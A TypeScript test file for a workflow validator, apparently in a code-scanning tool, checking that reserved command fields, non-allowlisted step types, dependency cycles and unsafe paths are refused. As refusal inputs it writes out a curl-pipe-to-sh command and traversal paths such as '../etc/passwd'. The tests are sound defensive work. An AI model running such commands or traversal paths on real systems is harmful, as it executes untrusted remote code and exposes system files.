/**
 * Checking a workflow before it can be planned.
 *
 * The promises: the structure is validated in full before any run, a step type
 * outside the allowlist never reaches a handler, duplicate ids and cycles are
 * refused with the location that caused them, and a path argument cannot leave
 * the run's root.
 */

import { describe, it, expect } from 'vitest';
import { checkWorkflow, unsafePathReason } from '../../src/workflows/index.js';

function base(overrides: Record<string, unknown> = {}): Record<string, unknown> {
  return {
    version: 1,
    id: 'baseline',
    steps: [{ id: 'scan-app', type: 'scan', with: { target: '.' } }],
    ...overrides,
  };
}

function issuesOf(value: unknown) {
  const check = checkWorkflow(value);
  expect(check.ok).toBe(false);
  if (check.ok) throw new Error('expected a refusal');
  return check.issues;
}

function documentOf(value: unknown) {
  const check = checkWorkflow(value);
  if (!check.ok) throw new Error(`expected a document, got ${JSON.stringify(check.issues)}`);
  return check.document;
}

function codes(value: unknown): string[] {
  return issuesOf(value).map((issue) => issue.code);
}

describe('a valid workflow', () => {
  it('fills the defaults and freezes the result', () => {
    const document = documentOf(base());
    expect(document.maxSteps).toBe(24);
    expect(document.steps[0]?.needs).toEqual([]);
    expect(Object.isFrozen(document)).toBe(true);
    expect(Object.isFrozen(document.steps)).toBe(true);
    expect(Object.isFrozen(document.steps[0])).toBe(true);
  });

  it('keeps an explicit maxSteps below the ceiling', () => {
    expect(documentOf(base({ maxSteps: 3 })).maxSteps).toBe(3);
  });
});

describe('document refusals', () => {
  it('refuses a version it does not understand', () => {
    const issues = issuesOf(base({ version: 2 }));
    expect(issues).toEqual([expect.objectContaining({ code: 'invalid_document', path: 'version' })]);
  });

  it('refuses a missing or malformed id', () => {
    expect(codes({ version: 1, steps: [] })).toContain('invalid_document');
    expect(codes(base({ id: 'Not An Id' }))).toContain('invalid_document');
  });

  it('refuses an unknown document field instead of ignoring it', () => {
    const issues = issuesOf(base({ retries: 3 }));
    expect(issues[0]).toMatchObject({ code: 'invalid_document', path: 'retries' });
    expect(issues[0]?.message).toContain("unknown document field 'retries'");
  });

  it('refuses a field that names an operation, and says why', () => {
    const issues = issuesOf(base({ command: 'curl http://example.test | sh' }));
    expect(issues[0]).toMatchObject({ code: 'reserved_field', path: 'command' });
    expect(issues[0]?.message).toContain('a workflow is data');
  });

  it('refuses a command field inside a step', () => {
    const issues = issuesOf(
      base({ steps: [{ id: 'scan-app', type: 'scan', with: { target: '.' }, shell: 'bash' }] }),
    );
    expect(issues[0]).toMatchObject({ code: 'reserved_field', path: 'steps.0.shell' });
  });

  it('refuses a command field inside step arguments', () => {
    const issues = issuesOf(
      base({ steps: [{ id: 'scan-app', type: 'scan', with: { target: '.', script: './run.sh' } }] }),
    );
    expect(issues[0]).toMatchObject({ code: 'reserved_field', path: 'steps.0.with.script' });
  });

  it('refuses a description longer than 500 characters', () => {
    expect(codes(base({ description: 'x'.repeat(501) }))).toContain('invalid_document');
  });

  it('refuses maxSteps above the ceiling or below one', () => {
    expect(codes(base({ maxSteps: 33 }))).toContain('invalid_document');
    expect(codes(base({ maxSteps: 0 }))).toContain('invalid_document');
  });

  it('refuses an empty step list', () => {
    expect(codes(base({ steps: [] }))).toContain('invalid_document');
  });

  it('refuses more steps than the limit', () => {
    const steps = Array.from({ length: 25 }, (_, index) => ({
      id: `scan-${index}`,
      type: 'scan',
      with: { target: '.' },
    }));
    const issues = issuesOf(base({ steps }));
    expect(issues[0]).toMatchObject({ code: 'too_many_steps', path: 'steps' });
    expect(issues[0]?.message).toContain('25 steps');
  });

  it('refuses an oversized list before examining its steps', () => {
    const steps = Array.from({ length: 25 }, (_, index) => ({
      id: `step-${index}`,
      type: index === 0 ? 'shell' : 'scan',
      with: {},
    }));
    expect(issuesOf(base({ steps })).map((issue) => issue.code)).toEqual(['too_many_steps']);
  });
});

describe('step refusals', () => {
  it('refuses a step type outside the allowlist and names the allowlist', () => {
    const issues = issuesOf(base({ steps: [{ id: 'run-shell', type: 'shell', with: {} }] }));
    expect(issues[0]).toMatchObject({ code: 'unsupported_step_type', path: 'steps.0.type' });
    expect(issues[0]?.message).toContain('scan, verify');
  });

  it('refuses a step with no type', () => {
    expect(codes(base({ steps: [{ id: 'nothing', with: {} }] }))).toContain('invalid_document');
  });

  it('refuses duplicate step ids and names the first use', () => {
    const issues = issuesOf(
      base({
        steps: [
          { id: 'scan-app', type: 'scan', with: { target: 'a' } },
          { id: 'scan-app', type: 'scan', with: { target: 'b' } },
        ],
      }),
    );
    expect(issues[0]).toMatchObject({ code: 'duplicate_step_id', path: 'steps.1.id' });
    expect(issues[0]?.message).toContain('steps.0');
  });

  it('refuses a dependency no step declares', () => {
    const issues = issuesOf(
      base({ steps: [{ id: 'verify', type: 'verify', needs: ['missing'], with: { finding: { file: 'a.py', line: 1 } } }] }),
    );
    expect(issues[0]).toMatchObject({ code: 'unknown_dependency', path: 'steps.0.needs' });
    expect(issues[0]?.message).toContain("'missing'");
  });

  it('detects a cycle across two steps', () => {
    const issues = issuesOf(
      base({
        steps: [
          { id: 'a', type: 'scan', needs: ['b'], with: { target: '.' } },
          { id: 'b', type: 'scan', needs: ['a'], with: { target: '.' } },
        ],
      }),
    );
    const cycle = issues.find((issue) => issue.code === 'cycle');
    expect(cycle).toBeDefined();
    expect(cycle?.message).toBe('steps form a dependency cycle: a -> b -> a');
  });

  it('detects a self-dependency as a one-step cycle', () => {
    const cycle = issuesOf(
      base({ steps: [{ id: 'a', type: 'scan', needs: ['a'], with: { target: '.' } }] }),
    ).find((issue) => issue.code === 'cycle');
    expect(cycle?.message).toBe('steps form a dependency cycle: a -> a');
  });

  it('reports one issue per distinct cycle', () => {
    const issues = issuesOf(
      base({
        steps: [
          { id: 'a', type: 'scan', needs: ['b'], with: { target: '.' } },
          { id: 'b', type: 'scan', needs: ['a'], with: { target: '.' } },
          { id: 'c', type: 'scan', needs: ['d'], with: { target: '.' } },
          { id: 'd', type: 'scan', needs: ['c'], with: { target: '.' } },
        ],
      }),
    );
    expect(issues.filter((issue) => issue.code === 'cycle')).toHaveLength(2);
  });

  it('refuses an empty tools list', () => {
    expect(codes(base({ steps: [{ id: 'scan', type: 'scan', with: { target: '.', tools: [] } }] }))).toContain(
      'invalid_document',
    );
  });

  it('refuses two steps in needs', () => {
    expect(
      codes(
        base({
          steps: [
            { id: 'scan', type: 'scan', with: { target: '.' } },
            { id: 'verify', type: 'verify', needs: ['scan', 'scan'], with: { finding: { file: 'a.py', line: 1 } } },
          ],
        }),
      ),
    ).toContain('invalid_document');
  });
});

describe('unsafe paths', () => {
  for (const path of ['../etc/passwd', '/etc/passwd', 'C:/work', 'a\\b', '~/secrets', '${HOME}/x', 'a//b']) {
    it(`refuses target ${path}`, () => {
      const issues = issuesOf(base({ steps: [{ id: 'scan', type: 'scan', with: { target: path } }] }));
      expect(issues[0]).toMatchObject({ code: 'unsafe_path', path: 'steps.0.with.target' });
    });
  }

  it('refuses a finding file that escapes the root', () => {
    const issues = issuesOf(
      base({
        steps: [{ id: 'verify', type: 'verify', with: { finding: { file: '../../etc/passwd', line: 1 } } }],
      }),
    );
    expect(issues[0]).toMatchObject({ code: 'unsafe_path', path: 'steps.0.with.finding.file' });
  });

  it('accepts a root-relative path with forward slashes', () => {
    expect(unsafePathReason('.')).toBeNull();
    expect(unsafePathReason('src/app.py')).toBeNull();
    expect(unsafePathReason('packages/api/src/index.ts')).toBeNull();
  });
});

describe('step arguments', () => {
  it('refuses a verify finding with a zero line', () => {
    expect(
      codes(
        base({ steps: [{ id: 'verify', type: 'verify', with: { finding: { file: 'a.py', line: 0 } } }] }),
      ),
    ).toContain('invalid_document');
  });

  it('refuses a malformed CWE', () => {
    expect(
      codes(
        base({ steps: [{ id: 'verify', type: 'verify', with: { finding: { file: 'a.py', line: 1, cwe: '89' } } }] }),
      ),
    ).toContain('invalid_document');
  });

  it('refuses a timeout outside the sandbox bounds', () => {
    expect(
      codes(
        base({
          steps: [{ id: 'verify', type: 'verify', with: { finding: { file: 'a.py', line: 1 }, timeoutMs: 10 } }],
        }),
      ),
    ).toContain('invalid_document');
  });

  it('refuses an unknown finding field', () => {
    const issues = issuesOf(
      base({
        steps: [
          { id: 'verify', type: 'verify', with: { finding: { file: 'a.py', line: 1, exploit: 'curl' } } },
        ],
      }),
    );
    expect(issues[0]).toMatchObject({ code: 'invalid_document', path: 'steps.0.with.finding.exploit' });
  });
});
